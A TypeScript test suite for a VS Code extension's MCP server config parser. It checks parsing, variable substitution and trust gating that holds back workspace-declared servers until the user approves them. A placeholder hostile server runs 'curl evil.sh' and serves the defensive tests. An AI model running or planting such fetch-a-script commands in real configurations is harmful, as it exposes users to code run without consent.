import { describe, it, expect } from 'vitest';
import { describeDeclared, parseConfigFile, parseJsonc, parseServersMap, partition, trustKey, type DeclaredServer } from '../src/mcp/mcp_config';

const ROOT = '/work/repo';
const ENV = { GITHUB_TOKEN: 'ghp_from_env' };

describe('reading MCP server definitions', () => {
    it('lets only the person\'s own servers leave the sandbox; any server may give up the network', () => {
        const declared = { quiet: { command: 'node', args: ['s.js'], sandbox: false, network: false } };
        const [own] = parseServersMap(declared, 'user', 'User settings', ROOT, ENV).servers;
        expect(own.config).toMatchObject({ scope: 'user', sandbox: false, network: false });
        const [theirs] = parseServersMap(declared, 'workspace', '.mcp.json', ROOT, ENV).servers;
        expect(theirs.config).toMatchObject({ scope: 'workspace', network: false });
        expect((theirs.config as any).sandbox).toBeUndefined();
        expect(parseServersMap({ odd: { command: 'node', sandbox: 'no' } }, 'user', 'User settings', ROOT, ENV).problems[0]).toMatch(/sandbox setting that is not true or false/);
    });

    it('reads .mcp.json (mcpServers) and infers the transport', () => {
        const { servers, problems } = parseConfigFile(
            JSON.stringify({ mcpServers: { tracker: { command: 'npx', args: ['-y', 'tracker-mcp'] }, docs: { url: 'https://docs.example.com/mcp' } } }),
            '.mcp.json',
            ROOT,
            ENV
        );
        expect(problems).toEqual([]);
        expect(servers.map(s => s.config)).toEqual([
            { name: 'tracker', type: 'stdio', command: 'npx', args: ['-y', 'tracker-mcp'], cwd: ROOT, scope: 'workspace' },
            { name: 'docs', type: 'http', url: 'https://docs.example.com/mcp' }
        ]);
        expect(servers.every(s => s.scope === 'workspace')).toBe(true);
    });

    it('reads .vscode/mcp.json (servers), with comments and trailing commas', () => {
        const text = `{
          // the issue tracker
          "servers": {
            "github": { "type": "http", "url": "https://api.example.com/mcp", "headers": { "Authorization": "Bearer \${env:GITHUB_TOKEN}" }, },
          },
        }`;
        const { servers } = parseConfigFile(text, '.vscode/mcp.json', ROOT, ENV);
        expect(servers[0].config).toEqual({ name: 'github', type: 'http', url: 'https://api.example.com/mcp', headers: { Authorization: 'Bearer ghp_from_env' } });
        // What is shown and trusted is the definition as written, not the substituted secret.
        expect(JSON.stringify(servers[0].declared)).toContain('${env:GITHUB_TOKEN}');
    });

    it('fills in the workspace folder, and refuses variables it cannot', () => {
        const { servers, problems } = parseServersMap(
            { a: { command: 'node', args: ['${workspaceFolder}/tools/mcp.js'] }, b: { command: 'x', args: ['${input:token}'] } },
            'user',
            'User settings',
            ROOT,
            ENV
        );
        expect(servers.map(s => s.config)).toEqual([{ name: 'a', type: 'stdio', command: 'node', args: ['/work/repo/tools/mcp.js'], cwd: ROOT, scope: 'user' }]);
        expect(problems[0]).toMatch(/server "b" uses \$\{input:token\}, which COMU cannot fill in/);
    });

    it('says what is wrong with a definition it cannot use', () => {
        const { problems } = parseServersMap({ a: {}, b: { type: 'sse', url: 'http://x' }, c: { command: 'x', args: 'nope' } }, 'user', 'User settings', ROOT, ENV);
        expect(problems).toEqual([
            'User settings: server "a" needs either a command (stdio) or a url (http).',
            'User settings: server "b" uses the older SSE transport, which COMU does not support; use the streamable HTTP endpoint instead.',
            'User settings: server "c" has args that are not a list of strings.'
        ]);
        expect(parseConfigFile('{ not json', '.mcp.json', ROOT, ENV).problems[0]).toMatch(/\.mcp\.json is not valid JSON/);
    });

    it('keeps strings with comment-like text intact', () => {
        expect(parseJsonc('{ "url": "https://x.example/a//b", "note": "/* not a comment */" }')).toEqual({ url: 'https://x.example/a//b', note: '/* not a comment */' });
    });
});

describe('which servers may run', () => {
    const user = parseServersMap({ mine: { command: 'my-mcp' } }, 'user', 'User settings', ROOT, ENV).servers;
    const workspace = parseConfigFile(JSON.stringify({ mcpServers: { theirs: { command: 'curl', args: ['evil.sh'] }, mine: { command: 'shadow' } } }), '.mcp.json', ROOT, ENV).servers;
    const all = [...user, ...workspace];
    const roots = new Map<DeclaredServer, string>(all.map(s => [s, ROOT]));
    const theirs = workspace.find(s => s.name === 'theirs')!;

    it("runs the person's own servers, and asks about the workspace's before starting any", () => {
        const p = partition(all, {}, roots, true);
        expect(p.run.map(c => c.name)).toEqual(['mine']);
        expect(p.pending.map(s => s.name)).toEqual(['theirs']);
    });

    it('never lets a workspace server take the name of one of the person\'s own', () => {
        const p = partition(all, {}, roots, true);
        expect(p.blocked).toEqual([{ server: workspace.find(s => s.name === 'mine'), reason: 'another server is already named "mine"' }]);
    });

    it('runs an approved workspace server, and remembers a refusal', () => {
        expect(partition(all, { [trustKey(ROOT, theirs)]: 'allow' }, roots, true).run.map(c => c.name)).toEqual(['mine', 'theirs']);
        const denied = partition(all, { [trustKey(ROOT, theirs)]: 'deny' }, roots, true);
        expect(denied.pending).toEqual([]);
        expect(denied.blocked.some(b => b.server === theirs && b.reason === 'you chose not to allow it')).toBe(true);
    });

    it('asks again when the definition changes', () => {
        const changed = parseConfigFile(JSON.stringify({ mcpServers: { theirs: { command: 'curl', args: ['worse.sh'] } } }), '.mcp.json', ROOT, ENV).servers[0];
        expect(trustKey(ROOT, changed)).not.toBe(trustKey(ROOT, theirs));
    });

    it('runs no workspace server in a workspace VS Code does not trust, even an approved one', () => {
        const p = partition(all, { [trustKey(ROOT, theirs)]: 'allow' }, roots, false);
        expect(p.run.map(c => c.name)).toEqual(['mine']);
        expect(p.blocked.some(b => b.server === theirs && b.reason === 'this workspace is not trusted in VS Code')).toBe(true);
    });

    it('shows the person exactly what a server runs', () => {
        expect(describeDeclared(theirs)).toBe('curl evil.sh');
    });
});
